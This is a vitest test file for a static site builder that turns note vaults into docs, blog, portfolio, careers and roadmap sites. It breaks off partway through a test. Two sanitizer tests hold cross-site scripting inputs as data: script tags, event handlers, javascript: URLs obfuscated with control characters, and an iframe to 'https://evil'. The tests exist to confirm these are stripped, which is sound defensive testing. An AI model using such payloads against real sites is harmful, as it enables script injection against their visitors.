import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { MemoryFileSystem, Vault } from '../../vault/src/index.ts'
import { customBlocks } from '@hatch/blocks'
import { NodeFileSystem } from '../../vault/src/node-fs.ts'
import { parseBlocks } from '../../markdown/src/index.ts'
import { renderBlocks, sanitizeHtml } from '@hatch/text'
import { buildSite, pageAsEmail } from './site.ts'
import { hasLocation } from '@hatch/media'
import { IMAGE_WIDTHS, type ImageSizer } from './fingerprint.ts'
import { parseForm } from './forms.ts'

const dec = new TextDecoder()
const text = (f: Map<string, Uint8Array>, p: string) => dec.decode(f.get(p))
const DEMO = join(import.meta.dirname, '../../../fixtures/demo-vault')

describe('publish', () => {
  it('shows a file name above code, and draws docs components', async () => {
    const md = '# Setup\n\n```js app.js\nlet a = 1\n```\n\n```ts title="b.ts"\nlet b = 2\n```\n\n```steps\nstep: One\nFirst.\n```\n'
    const { files } = await buildSite(await Vault.open(new MemoryFileSystem({ 'Docs/Setup.md': md })), { title: 'T', kind: 'docs', folders: ['Docs'] })
    const page = text(files, 'setup/index.html')
    expect(page).toContain('<figure class="code"><figcaption class="code-title">app.js</figcaption><pre data-lang="js"><code class="language-js">')
    expect(page).toContain('<figcaption class="code-title">b.ts</figcaption>')
    // A step's title is a heading, so On this page lists it
    expect(page).toContain('<h2 class="hb-step-title" id="one">One</h2><p>First.</p>')
  })

  it('builds only the pages asked for, the same as in a full build', async () => {
    const vault = await Vault.open(new MemoryFileSystem({ 'Docs/A.md': '# A\n\nSee [[B]].', 'Docs/B.md': '# B\n\nBack to [[A]].', 'Docs/C.md': '# C' }))
    const config = { title: 'T', kind: 'docs' as const, folders: ['Docs'] }
    const full = await buildSite(vault, config)
    const one = await buildSite(vault, config, { only: new Set(['Docs/B.md']) })
    expect(text(one.files, 'b/index.html')).toBe(text(full.files, 'b/index.html'))
    expect(one.files.has('a/index.html')).toBe(false)
    expect(one.files.has('c/index.html')).toBe(false)
    // What the page needs from the rest is all there: styles, search, every page in the sidebar
    expect(text(one.files, 'site.css')).toBe(text(full.files, 'site.css'))
    expect(text(one.files, 'search.json')).toBe(text(full.files, 'search.json'))
    expect(one.pages.map((p) => p.path)).toEqual(full.pages.map((p) => p.path))
  })

  it('docs show npm commands for every package manager, previews, folded code and arrows by the title', async () => {
    const long = Array.from({ length: 20 }, (_, i) => `line ${i}`).join('\n')
    const md = `# Setup\n\n## Install\n\n\`\`\`bash\nnpx shadcn@latest add button\nnpm install -D tailwindcss\n\`\`\`\n\n\`\`\`bash\ncd app && npm install\n\`\`\`\n\n\`\`\`steps\nstep: Add it\nDone.\n\`\`\`\n\n\`\`\`\`preview\n**Bold**\n\`\`\`\`\n\n\`\`\`tsx collapse demo.tsx\n${long}\n\`\`\`\n\n\`\`\`tsx collapse short.tsx\nshort\n\`\`\`\n`
    const fs = new MemoryFileSystem({ 'Docs/Setup.md': md, 'Docs/Zed.md': '# Zed\n', 'Blog/Post.md': '# Post\n\n```bash\nnpm install x\n```\n' })
    const { files } = await buildSite(await Vault.open(fs), { title: 'T', kind: 'docs', folders: ['Docs'] })
    const page = text(files, 'setup/index.html')
    const box = /<div class="hb-tabs hb-codegroup" data-hb-tabs data-hb-sync="pm">[\s\S]*?<\/div><\/div>/.exec(page)?.[0] ?? ''
    expect([...box.matchAll(/role="tab"[^>]*>(\w+)</g)].map((m) => m[1])).toEqual(['pnpm', 'npm', 'yarn', 'bun'])
    const tabs = box.replace(/<span[^>]*>|<\/span>/g, '')
    expect(tabs).toContain('pnpm dlx shadcn@latest add button\npnpm add -D tailwindcss')
    expect(tabs).toContain('bunx --bun shadcn@latest add button\nbun add -D tailwindcss')
    expect(tabs).toContain('yarn dlx shadcn@latest add button\nyarn add -D tailwindcss')
    // A line that isn't an npm command keeps the block as written
    expect(page.replace(/<\/?span[^>]*>/g, '')).toContain('cd app &amp;&amp; npm install')
    expect(page).toMatch(/<h3 class="hb-step-title" id="add-it">Add it<\/h3>/)
    expect(page).toMatch(/<li class="l3"><a href="#add-it">Add it<\/a><\/li>/)
    expect(page).toContain('<figure class="hb-preview"><div class="hb-preview-stage"><p><strong>Bold</strong></p></div><details class="hb-preview-code">')
    expect(page).toContain('<div class="hb-fold" data-folded><figure class="code"><figcaption class="code-title">demo.tsx</figcaption>')
    expect(page).toContain('<figcaption class="code-title">short.tsx</figcaption>')
    expect(page).not.toContain('<div class="hb-fold" data-folded><figure class="code"><figcaption class="code-title">short.tsx')
    expect(page).toMatch(/<span class="btn page-step" aria-hidden="true">.*<\/span><a class="btn page-step" href="..\/zed\/" aria-label="Next: Zed">/)
  })

  it('leaves npm commands alone outside docs sites', async () => {
    const { files } = await buildSite(await Vault.open(new MemoryFileSystem({ 'B/Post.md': '# Post\n\n```bash\nnpm install x\n```\n', 'B/Other.md': 'Hi' })), {
      title: 'T',
      kind: 'blog',
      folders: ['B'],
    })
    const page = text(files, 'b/post/index.html')
    expect(page).not.toContain('data-hb-sync')
    expect(page.replace(/<\/?span[^>]*>/g, '')).toContain('npm install x')
  })

  it("draws the vault's own components, read from that vault, with their pictures and scroll script", async () => {
    const carousel = readFileSync(join(import.meta.dirname, '../../blocks/src/testdata/carousel.yaml'), 'utf8')
    const png = new Uint8Array([137, 80, 78, 71])
    const fs = new MemoryFileSystem({ '.hatch/components/carousel.yaml': carousel, 'Docs/Trip.md': '# Trip\n\n```carousel\nslides:\n  - image: "[[beach.png]]"\n    caption: The beach\n```\n' })
    await fs.writeBinary('Docs/beach.png', png)
    const { files } = await buildSite(await Vault.open(fs), { title: 'T', kind: 'docs', folders: ['Docs'] })
    const page = text(files, 'trip/index.html')
    const named = (re: RegExp) => [...files.keys()].find((k) => re.test(k))
    const beach = named(/^assets\/beach\.[0-9a-f]{10}\.png$/)
    expect(beach).toBeDefined()
    expect(page).toContain(`<div class="hb-custom hb-x-carousel" data-hb-custom="carousel">`)
    expect(page).toContain(`<img src="../${beach}" alt="The beach" loading="lazy">`)
    expect(page).toContain(`<script src="../${named(/^blocks\.[0-9a-f]{10}\.js$/)}" defer>`)
    expect(text(files, named(/^site\.[0-9a-f]{10}\.css$/)!)).toContain('.hb-custom.hb-x-carousel .track {')
    // Nothing left behind for whatever builds next
    expect(customBlocks()).toEqual([])
  })

  it('builds a docs site from chosen folders, with relative links and only the files it uses', async () => {
    const v = await Vault.open(new NodeFileSystem(DEMO))
    const { files, pages, warnings } = await buildSite(v, { title: 'Cabin notes', kind: 'docs', folders: ['Projects'] })
    expect(warnings).toEqual(['Cabin links to "Welcome", which isn\'t published.'])
    expect(pages.map((p) => p.path).sort()).toEqual(['Projects/Cabin.md', 'Projects/Solar sizing.md'])
    // Static files carry their content hash in the name
    expect([...files.keys()].sort().map((k) => k.replace(/\.[0-9a-f]{10}\./, '.#.').replace(/^favicon\.[0-9a-f]{8}\./, 'favicon.#.'))).toEqual([
      '404.html',
      'assets/site-sketch.#.png',
      'blocks.#.js',
      'cabin.md',
      'cabin/index.html',
      'docs.#.js',
      'favicon.#.svg',
      'index.html',
      'llms-full.txt',
      'llms.txt',
      'mode.#.js',
      'pictures.#.js',
      'robots.txt',
      'search.#.js',
      'search.json',
      'side.#.js',
      'site.#.css',
      'solar-sizing.md',
      'solar-sizing/index.html',
    ])
    const named = (prefix: string) => [...files.keys()].find((k) => k.startsWith(prefix))!
    const solar = text(files, 'solar-sizing/index.html')
    expect(solar).toContain('href="../cabin/"') // [[Cabin]] links to the published page
    expect(solar).toContain('<math') // math as MathML
    expect(solar).toContain(`href="../${named('site.')}"`)
    const cabin = text(files, 'cabin/index.html')
    expect(cabin).toContain(`src="../${named('assets/site-sketch.')}"`)
    // Pictures open in the viewer, and only pages with pictures in their text load it
    expect(cabin).toMatch(/<script src="\.\.\/pictures\.[0-9a-f]{10}\.js" defer>/)
    expect(solar).not.toContain('pictures.')
    // Welcome isn't published: its name shows, but not as a link
    expect(cabin).toMatch(/<span class="unpublished">Welcome<\/span>/)
    expect(cabin).not.toContain('welcome/')
  })

  it('fetches the next page on intent, and hosted pages report prefetched visits', async () => {
    const vault = await Vault.open(new MemoryFileSystem({ 'Docs/A.md': '# A\n\nSee [[B]].\n', 'Docs/B.md': '# B\n' }))
    const own = await buildSite(vault, { title: 'T', kind: 'docs', folders: ['Docs'], transitions: true })
    const page = text(own.files, 'a/index.html')
    const rules = JSON.parse(/<script type="speculationrules">(.*?)<\/script>/.exec(page)![1]!)
    expect(rules.prefetch[0].eagerness).toBe('moderate')
    expect(rules.prefetch[0].where.selector_matches).toMatch(/^a\[href\]:not\(.*\[href\*=':'\]/)
    // Links to files (a video, a zip) aren't fetched on hover
    expect(rules.prefetch[0].where.selector_matches).toContain("[href$='.mp4' i]")
    expect(
      text(
        own.files,
        [...own.files.keys()].find((k) => /^site\.[0-9a-f]{10}\.css$/.test(k))!,
      ),
    ).toContain('@view-transition{navigation:auto}')
    // Only the Hatch server counts visits, so only hosted sites carry the beacon
    expect([...own.files.keys()].some((k) => k.startsWith('seen.'))).toBe(false)
    const hosted = await buildSite(vault, { title: 'T', kind: 'docs', folders: ['Docs'], hosted: 'alex' })
    expect(text(hosted.files, 'a/index.html')).toMatch(/<script src="\.\.\/seen\.[0-9a-f]{10}\.js" defer><\/script>/)
  })

  it('opens the docs page list from the header on phones', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'Docs/One.md': '# One\n\nFirst.', 'Docs/Two.md': '# Two\n\nSecond.' }))
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'one/index.html')
    // The same list twice: the sidebar for wide screens, a popover the header's menu button opens for narrow ones
    expect(html).toContain('<button type="button" class="menu-open" popovertarget="docs-menu" aria-label="Pages">')
    expect(html).toMatch(/<div id="docs-menu" class="docs-menu" popover><nav class="sidebar-list" aria-label="Pages">[\s\S]*href="\.\.\/two\/"[\s\S]*<\/nav><\/div>/)
    expect(html.match(/aria-current="page"/g)).toHaveLength(2)
    expect(html).not.toMatch(/<details[^>]*\sopen/)
    expect(html).toContain('data-theme-toggle')
    const blogSite = await buildSite(await Vault.open(new MemoryFileSystem({ 'B/One.md': '# One', 'B/Two.md': '# Two' })), { title: 'T', kind: 'blog', folders: ['B'] })
    expect(text(blogSite.files, 'b/one/index.html')).not.toContain('docs-menu')
  })

  it('keeps the no-script page disclosure for phones in the shared styles', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'Docs/One.md': '# One\n\nFirst.', 'Docs/Two.md': '# Two\n\nSecond.' }))
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const css = text(
      files,
      [...files.keys()].find((k) => /^site\.[0-9a-f]+\.css$/.test(k))!,
    )
    expect(css).toMatch(/@media \(max-width:760px\)\{[^@]*\.sidebar\{display:none\}\.sidebar-menu\{display:block/)
    expect(css).toContain('.sidebar-menu{display:none}')
    // A site with no sidebar gets neither
    const blog = await buildSite(await Vault.open(new MemoryFileSystem({ 'B/index.md': '# Hi' })), { title: 'T', kind: 'blog', folders: ['B'] })
    expect(text(blog.files, 'index.html')).not.toContain('sidebar-menu')
  })

  it('respects publish: true and publish: false', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'A.md': '---\npublish: true\n---\n# A', 'B.md': '# B', 'Docs/C.md': '# C', 'Docs/Secret.md': '---\npublish: false\n---\n# Secret' }))
    const { pages } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    expect(pages.map((p) => p.path).sort()).toEqual(['A.md', 'Docs/C.md'])
  })

  it('writes tag pages where their links lead, for tags in any script, nested tags and #', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'Blog/One.md': '---\ndate: 2026-01-02\ntags: [日本, area/sub, c#, plain]\n---\n# One\n' }))
    const { files } = await buildSite(v, { title: 'Blog', kind: 'blog', folders: ['Blog'] })
    const post = text(files, 'blog/one/index.html')
    const hrefs = [...post.matchAll(/class="tag" href="\.\.\/\.\.\/tags\/([^"]+)"/g)].map((m) => m[1]!)
    expect(hrefs.length).toBe(4)
    // A host decodes the address and looks for that file
    for (const h of hrefs) expect(files.has(`tags/${decodeURIComponent(h)}index.html`), h).toBe(true)
    expect(files.has('tags/plain/index.html')).toBe(true)
    expect(files.has('tags/area/sub/index.html')).toBe(true)
    // The nested tag's page links back up the right number of folders
    expect(text(files, 'tags/area/sub/index.html')).toContain('href="../../../blog/one/"')
  })

  it('tags that differ only in letters a path can’t hold get pages of their own', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Blog/One.md': '---\ndate: 2026-01-02\ntags: [c#]\n---\n# One\n',
        'Blog/Two.md': '---\ndate: 2026-01-03\ntags: [c-]\n---\n# Two\n',
        'Blog/Three.md': '---\ndate: 2026-01-04\ntags: [c?]\n---\n# Three\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'Blog', kind: 'blog', folders: ['Blog'] })
    const pages = [...files.keys()].filter((f) => f.startsWith('tags/c') && f.endsWith('index.html'))
    expect(pages).toHaveLength(3)
    expect(text(files, 'tags/c-/index.html')).toContain('Two')
    expect(text(files, 'tags/c-/index.html')).not.toContain('Three')
  })

  it('makes a blog with dated posts, tags and a feed', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Blog/index.md': '# Hello\n\nI write about building things.\n',
        'Blog/First.md': '---\ndate: 2026-01-02\ntags: [build]\n---\n# First post\n\nFirst words.\n',
        'Blog/Second.md': '---\ndate: 2026-03-04\n---\n# Second post\n\nMore words.\n',
        'Blog/About.md': '# About\n\nMe.\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'Blog', kind: 'blog', folders: ['Blog'], url: 'https://example.com/' })
    const home = text(files, 'index.html')
    expect(home.indexOf('Second post')).toBeLessThan(home.indexOf('First post'))
    expect(home).toContain('I write about building things.')
    expect(files.has('tags/build/index.html')).toBe(true)
    expect(text(files, 'feed.xml')).toContain('<link>https://example.com/blog/second/</link>')
    expect(text(files, 'sitemap.xml')).toContain('https://example.com/blog/first/')
    expect(home).toContain('>About</a>')
    // Each post leads to the one before and after it in time. About isn't a post, so it has none
    const first = text(files, 'blog/first/index.html')
    expect(first).toMatch(/<small>Newer<\/small>Second post/)
    expect(first).not.toContain('<small>Older</small>')
    expect(text(files, 'blog/second/index.html')).toMatch(/<small>Older<\/small>First post/)
    expect(text(files, 'blog/about/index.html')).not.toContain('class="pager"')
  })

  it('makes a portfolio with project cards', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Site/Home.md': '# Alex\n\nEngineer who builds things.\n',
        'Site/Projects/Hatch.md': '---\ndescription: Notes for you and your agents\n---\n# Hatch\n',
        'Site/Projects/Lattice.md': '# Lattice\n\nA NAS.\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'Alex', kind: 'portfolio', folders: ['Site'], home: 'Site/Home.md' })
    const home = text(files, 'index.html')
    expect(home).toContain('class="cards"')
    expect(home).toContain('Notes for you and your agents')
    expect(home).toContain('href="site/projects/hatch/"')
    // A project without a cover is a card of words, not an empty picture
    expect(home).not.toContain('<img')
  })

  it('keeps the home page and About out of the work grid when the folder is called Portfolio', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Portfolio/index.md': '# Jun\n\nDesigner.\n',
        'Portfolio/About.md': '# About\n\nTen years.\n',
        'Portfolio/Work/Ledger.md': '---\ncover: "[[l.png]]"\n---\n# Ledger\n',
        'Portfolio/Work/l.png': 'png',
      }),
    )
    const { pages, files } = await buildSite(v, { title: 'Jun', kind: 'portfolio', folders: ['Portfolio'] })
    expect(pages.filter((p) => p.kind === 'project').map((p) => p.title)).toEqual(['Ledger'])
    // The cover on the project's own page is relative to that page
    const ledger = pages.find((p) => p.title === 'Ledger')!
    const depth = ledger.url.split('/').filter(Boolean).length
    expect(text(files, `${ledger.url}index.html`)).toContain(`class="cover" src="${'../'.repeat(depth)}${ledger.cover}"`)
  })

  it('strips scripts and event handlers from HTML in notes', async () => {
    expect(sanitizeHtml('<p onclick="x()">Hi <script>alert(1)</script><a href="javascript:alert(1)">x</a><img src=x onerror=alert(1)></p>')).toBe(
      '<p>Hi <a rel="noopener nofollow">x</a><img src="x"></p>',
    )
    const v = await Vault.open(
      new MemoryFileSystem({
        'A.md': '---\npublish: true\n---\n# A\n\n<div><iframe src="https://evil"></iframe><b onmouseover="x">bold</b></div>\n\nInline <span style="color:red" onclick="y">ok</span>\n',
      }),
    )
    const html = text((await buildSite(v, { title: 'T', kind: 'docs' })).files, 'a/index.html')
    expect(html).not.toMatch(/iframe|onmouseover|onclick|style="color/)
    expect(html).toContain('<b>bold</b>')
  })

  it("keeps a note out for any publish value that isn't plainly true", async () => {
    const notes: Record<string, string> = {}
    const offs = ['False', 'no', 'off', '0', 'false # draft', '']
    offs.forEach((v, i) => (notes[`Blog/off${i}.md`] = `---\npublish: ${v}\n---\nsecret ${i}\n`))
    notes['Blog/caps.md'] = '---\nPublish: false\n---\nsecret caps\n'
    notes['Blog/on.md'] = '---\npublish: true\n---\nhello\n'
    notes['Blog.md'] = 'folder note, not in the folder\n'
    const v = await Vault.open(new MemoryFileSystem(notes))
    const { pages, files } = await buildSite(v, { title: 'B', kind: 'blog', folders: ['Blog'] })
    expect(pages.map((p) => p.path)).toEqual(['Blog/on.md'])
    expect(text(files, 'search.json')).not.toContain('secret')
  })

  it('drops script URLs hidden with control characters, Obsidian comments and dot tags', async () => {
    expect(sanitizeHtml('<a href="&#1;javascript:alert(1)">x</a>')).not.toContain('href')
    expect(sanitizeHtml('<a href="jav&#9;ascript:alert(1)">x</a>')).not.toContain('href')
    expect(sanitizeHtml('<a href="https://ok.example">x</a>')).toContain('href="https://ok.example"')
    const v = await Vault.open(new MemoryFileSystem({ 'a.md': '---\ntags: [.., ok]\n---\nShown %%hidden thought%% and `%%code%%`\n' }))
    const { files } = await buildSite(v, { title: 'T', kind: 'blog', folders: [''] })
    const html = [...files.keys()]
      .filter((k) => k.endsWith('.html'))
      .map((k) => text(files, k))
      .join('')
    expect(html).not.toContain('hidden thought')
    expect(html).toContain('%%code%%')
    expect([...files.keys()].some((k) => k.includes('..'))).toBe(false)
  })

  it('turns a page into an email with absolute links and a text copy', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({ 'Blog/hi.md': '---\ndate: 2026-01-02\n---\n# Hi\n\nSee [[other]] and [site](https://x.example). Area is $x^2$.\n', 'Blog/other.md': '# Other\n' }),
    )
    const { pages } = await buildSite(v, { title: 'B', kind: 'blog', folders: ['Blog'], hosted: 'b', newsletter: true })
    const hi = pages.find((p) => p.path === 'Blog/hi.md')!
    const mail = pageAsEmail(hi, 'https://b.sites.example/')
    expect(mail.url).toBe(`https://b.sites.example/${hi.url}`)
    expect(mail.html).toMatch(/href="https:\/\/b\.sites\.example\/[^"]*other\/"/)
    expect(mail.text).toContain('See other (https://b.sites.example/')
    expect(mail.html).not.toContain('class="anchor"')
    expect(mail.html).not.toContain('<h1')
    expect(mail.html).toContain('<code>x^2</code>')
  })

  it('sends a callout as a quote with its title in bold', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'Blog/hi.md': '---\ndate: 2026-01-02\n---\n# Hi\n\n> [!tip] A rule\n> Own your files.\n' }))
    const { pages } = await buildSite(v, { title: 'B', kind: 'blog', folders: ['Blog'], hosted: 'b', newsletter: true })
    const mail = pageAsEmail(pages[0]!, 'https://b.sites.example/')
    expect(mail.html).toMatch(/<blockquote><p><strong>A rule<\/strong><\/p>\s*<p>Own your files\.<\/p>\s*<\/blockquote>/)
  })

  it('adds a subscribe form only for hosted sites with email updates on', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'a.md': '# A\n' }))
    const on = await buildSite(v, { title: 'T', kind: 'blog', folders: [''], hosted: 't', newsletter: true })
    const off = await buildSite(v, { title: 'T', kind: 'blog', folders: [''], newsletter: true })
    expect(text(on.files, 'index.html')).toContain('action="__subscribe"')
    expect(text(off.files, 'index.html')).not.toContain('__subscribe')
  })

  it('builds a careers site: open roles by team, job pages with a form, and jobs.json', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Careers/index.md': '# Join us\n\nWe build tools for writing.\n',
        'Careers/Jobs/Designer.md':
          '---\nteam: Design\nlocation: Remote\nemployment: Full-time\nsalary: $120k to $150k\nquestions:\n  - Why Hatch?\n---\n# Product designer\n\nYou will design things.\n',
        'Careers/Jobs/Engineer.md': '---\nteam: Engineering\nlocation: Bentonville, AR\n---\n# Engineer\n',
        'Careers/Jobs/Old.md': '---\nteam: Engineering\nstatus: closed\n---\n# Old role\n',
        'Careers/Benefits.md': '# Benefits\n',
      }),
    )
    const { files, pages } = await buildSite(v, { title: 'Hatch careers', kind: 'careers', folders: ['Careers'], hosted: 'hatch-jobs' })
    const home = text(files, 'index.html')
    expect(home).toContain('Product designer')
    expect(home).toContain('data-team="Design"')
    expect(home).not.toContain('Old role')
    const designer = pages.find((p) => p.path === 'Careers/Jobs/Designer.md')!
    const page = text(files, `${designer.url}index.html`)
    expect(page).toMatch(/action="(\.\.\/)+__apply"/)
    expect(page).toContain('name="q0"')
    expect(page).toContain('Why Hatch?')
    expect(page).toContain('$120k to $150k')
    const old = pages.find((p) => p.path === 'Careers/Jobs/Old.md')!
    expect(text(files, `${old.url}index.html`)).toContain('This role is closed')
    expect(text(files, `${old.url}index.html`)).not.toContain('__apply')
    const jobs = JSON.parse(text(files, 'jobs.json')).jobs
    expect(jobs.map((j: { title: string; open: boolean }) => [j.title, j.open]).sort()).toEqual([
      ['Engineer', true],
      ['Old role', false],
      ['Product designer', true],
    ])
    expect(text(files, `${pages.find((p) => p.path === 'Careers/Benefits.md')!.url}index.html`)).not.toContain('__apply')
    // Not hosted: no form, since there is nowhere to send it
    const local = await buildSite(v, { title: 'Hatch careers', kind: 'careers', folders: ['Careers'] })
    expect(text(local.files, `${designer.url}index.html`)).not.toContain('__apply')
  })

  it('reads form blocks people can write by hand', () => {
    const f = parseForm(
      'title: Contact us\nfolder: ../Inbox/./Leads\nfields:\n  - Name*\n  - Message (long)*\n  - Email (email)\n  - Plan (Free | Pro | Team)\n  - Subscribe (checkbox)\n  - Name\n  - Full name (first, last)',
      'contact',
    )!
    expect(f.folder).toBe('Inbox/Leads')
    expect(f.fields.map((x) => [x.name, x.type, x.required])).toEqual([
      ['name', 'text', true],
      ['message', 'long', true],
      ['email', 'email', false],
      ['plan', 'choice', false],
      ['subscribe', 'checkbox', false],
      ['name-2', 'text', false],
      ['full-name', 'text', false],
    ])
    expect(f.fields[6]!.label).toBe('Full name (first, last)')
    expect(f.fields[3]!.options).toEqual(['Free', 'Pro', 'Team'])
    expect(parseForm('title: Empty', 'x')).toBeNull()
  })

  it('forms take align, on the page and in the stylesheet, and tick boxes are the shared checkbox', async () => {
    const { formHtml, FORMS_CSS } = await import('./forms.ts')
    const { siteCss } = await import('./templates.ts')
    const { hatchLight, hatchDark, CONTROLS_CSS } = await import('@hatch/theme')
    const src = 'title: Hi\nfolder: Leads\nfields:\n  - Name*\n  - Subscribe (checkbox)\n'
    const plain = parseForm(src, 'x')!
    expect(plain.align).toBeUndefined()
    expect(JSON.stringify(plain)).not.toContain('align')
    expect(formHtml(plain, './', true)).toContain('<section class="site-form" ')
    expect(parseForm(`${src}align: left\n`, 'x')!.align).toBeUndefined()
    expect(parseForm(`${src}align: sideways\n`, 'x')!.align).toBeUndefined()
    for (const a of ['center', 'right', 'full'] as const) {
      const f = parseForm(`${src}align: ${a}\n`, 'x')!
      expect(f.align).toBe(a)
      expect(formHtml(f, './', true)).toContain(`<section class="site-form align-${a}" `)
      expect(FORMS_CSS).toContain(`.site-form.align-${a}{`)
    }
    expect(formHtml(plain, './', true)).toContain('<input type="checkbox" class="h-checkbox" name="subscribe"')
    // One checkbox look, the same text the app installs
    const css = siteCss(hatchLight, hatchDark)
    expect(css).toContain(CONTROLS_CSS)
    expect(css).not.toContain('accent-color')
    expect(css).toContain('.prose li::marker{color:var(--h-text-faint)}')
  })

  it('aligned pictures still hide in the other color mode', async () => {
    const { siteCss } = await import('./templates.ts')
    const { hatchLight, hatchDark } = await import('@hatch/theme')
    const css = siteCss(hatchLight, hatchDark)
    // Same specificity, so the hiding rule must come after the alignment one
    const align = css.indexOf('.prose img:is(.align-center,.align-right){display:block}')
    expect(align).toBeGreaterThan(-1)
    expect(css.indexOf('.prose img.only-dark{display:none}')).toBeGreaterThan(align)
    expect(css).toContain(':root[data-theme=dark] .prose img.only-dark.align-center,:root[data-theme=dark] .prose img.only-dark.align-right{display:block}')
  })

  it('builds a roadmap: items by status, votes, ideas form, changelog', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Roadmap/index.md': '# Hatch roadmap\n\nWhat we are building.\n',
        'Roadmap/Items/Sync.md': '---\nstatus: In progress\nvotes: 12\n---\n# Faster sync\n\nMake sync quicker.\n',
        'Roadmap/Items/Canvas.md': '---\nstatus: Done\n---\n# Canvas\n',
        'Roadmap/Items/Mobile.md': '---\nstatus: Planned\nvotes: 30\n---\n# Mobile app\n',
        'Roadmap/Changelog/1.2.md': '---\ndate: 2026-11-01\n---\n# 1.2 is out\n',
        'Roadmap/Contact.md': '# Contact\n\n```form\ntitle: Say hi\nfolder: Leads\nfields:\n  - Name*\n```\n',
      }),
    )
    const { files, pages } = await buildSite(v, { title: 'Hatch', kind: 'roadmap', folders: ['Roadmap'], hosted: 'hatch-roadmap', ideas: true })
    const home = text(files, 'index.html')
    expect(home.indexOf('Planned')).toBeLessThan(home.indexOf('In progress'))
    expect(home).toContain('Faster sync')
    expect(home).toContain('action="__vote"')
    expect(home).toContain('Suggest an idea')
    expect(home).toContain('href="posts/"')
    expect(text(files, 'posts/index.html')).toContain('1.2 is out')
    expect(text(files, 'posts/index.html')).not.toContain('Faster sync')
    const items = JSON.parse(text(files, 'roadmap.json')).items
    expect(items).toHaveLength(3)
    expect(JSON.stringify(items)).not.toContain('Roadmap/')
    const forms = JSON.parse(text(files, 'forms.json')).forms.map((f: { id: string; folder: string }) => [f.id, f.folder])
    expect(forms).toEqual([
      ['say-hi', 'Leads'],
      ['ideas', 'Ideas'],
    ])
    const contact = pages.find((p) => p.path === 'Roadmap/Contact.md')!
    expect(text(files, `${contact.url}index.html`)).toMatch(/action="(\.\.\/)+__form"/)
  })
  it('merges duplicate roadmap ideas: off the board, pointing to the one they went into', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'R/index.md': '# Roadmap\n',
        'R/Sync.md': '---\nstatus: Planned\n---\n# Sync\n',
        'R/Faster sync.md': '---\nstatus: Under review\nmerged: "[[Quicker sync]]"\n---\n# Faster sync\n',
        'R/Quicker sync.md': '---\nstatus: Under review\nmerged: "[[Sync|the sync item]]"\n---\n# Quicker sync\n',
        'R/Loop A.md': '---\nstatus: Planned\nmerged: "[[Loop B]]"\n---\n# Loop A\n',
        'R/Loop B.md': '---\nstatus: Planned\nmerged: "[[Loop A]]"\n---\n# Loop B\n',
      }),
    )
    const { files, pages } = await buildSite(v, { title: 'R', kind: 'roadmap', folders: ['R'], hosted: 'r' })
    const home = text(files, 'index.html')
    expect(home).not.toContain('Faster sync')
    expect(home).not.toContain('Quicker sync')
    // A loop merges nothing
    expect(home).toContain('Loop A')
    const items = JSON.parse(text(files, 'roadmap.json')).items as { title: string; merged?: string[] }[]
    expect(items.map((i) => i.title).sort()).toEqual(['Loop A', 'Loop B', 'Sync'])
    expect(items.find((i) => i.title === 'Sync')!.merged).toHaveLength(2)
    const dupe = pages.find((p) => p.path === 'R/Faster sync.md')!
    const page = text(files, `${dupe.url}index.html`)
    expect(page).toMatch(/Merged into <a href="(\.\.\/)+r\/sync\/">Sync<\/a>/)
    expect(page).not.toContain('__vote')
  })
  it('builds a roadmap embed: the most-voted open items, linking out', async () => {
    const notes: Record<string, string> = { 'R/index.md': '# Roadmap\n', 'R/Shipped.md': '---\nstatus: Done\nvotes: 99\n---\n# Shipped\n' }
    for (let i = 1; i <= 10; i++) notes[`R/Idea ${i}.md`] = `---\nstatus: Planned\nvotes: ${i}\n---\n# Idea ${i}\n`
    const { files } = await buildSite(await Vault.open(new MemoryFileSystem(notes)), { title: 'R', kind: 'roadmap', folders: ['R'], hosted: 'r' })
    const embed = text(files, 'embed.html')
    expect([...embed.matchAll(/class="rm-title">([^<]+)/g)].map((m) => m[1])).toEqual(['Idea 10', 'Idea 9', 'Idea 8', 'Idea 7', 'Idea 6', 'Idea 5', 'Idea 4', 'Idea 3'])
    expect(embed).toContain('See all 10 on the roadmap')
    expect(embed).toContain('target="_blank"')
    expect(embed).not.toContain('__vote"')
  })
  it('renders blocks: contents filled in at the end, tabs with their script, links through the site', async () => {
    const note =
      '# Guide\n\n```toc\ndepth: 2\n```\n\n## Setup\n\n```tabs\ntab: Mac\n### Not in contents\nUse **brew**\ntab: Linux\nUse apt\n```\n\n```button\ntext: Next\nlink: "[[Other]]"\n```\n\n```chart\ntype: bar\nlabels: [a]\nseries:\n  - data: [1]\n```\n\n## Later\n'
    const v = await Vault.open(new MemoryFileSystem({ 'Docs/Guide.md': note, 'Docs/Other.md': '# Other\n' }))
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'guide/index.html')
    expect(html).toMatch(/hb-toc[\s\S]*href="#setup"[\s\S]*href="#later"/)
    expect(/<nav class="hb-toc"[^]*?<\/nav>/.exec(html)![0]).not.toContain('Not in contents')
    expect(html).toContain('<strong>brew</strong>')
    const named = (prefix: string) => [...files.keys()].find((k) => k.startsWith(prefix))!
    expect(html).toContain(`src="../${named('blocks.')}"`)
    expect(html).toContain('href="../other/"')
    expect(html).toContain('class="hb-chart"')
    expect(text(files, named('blocks.'))).toContain('data-hb-tabs')
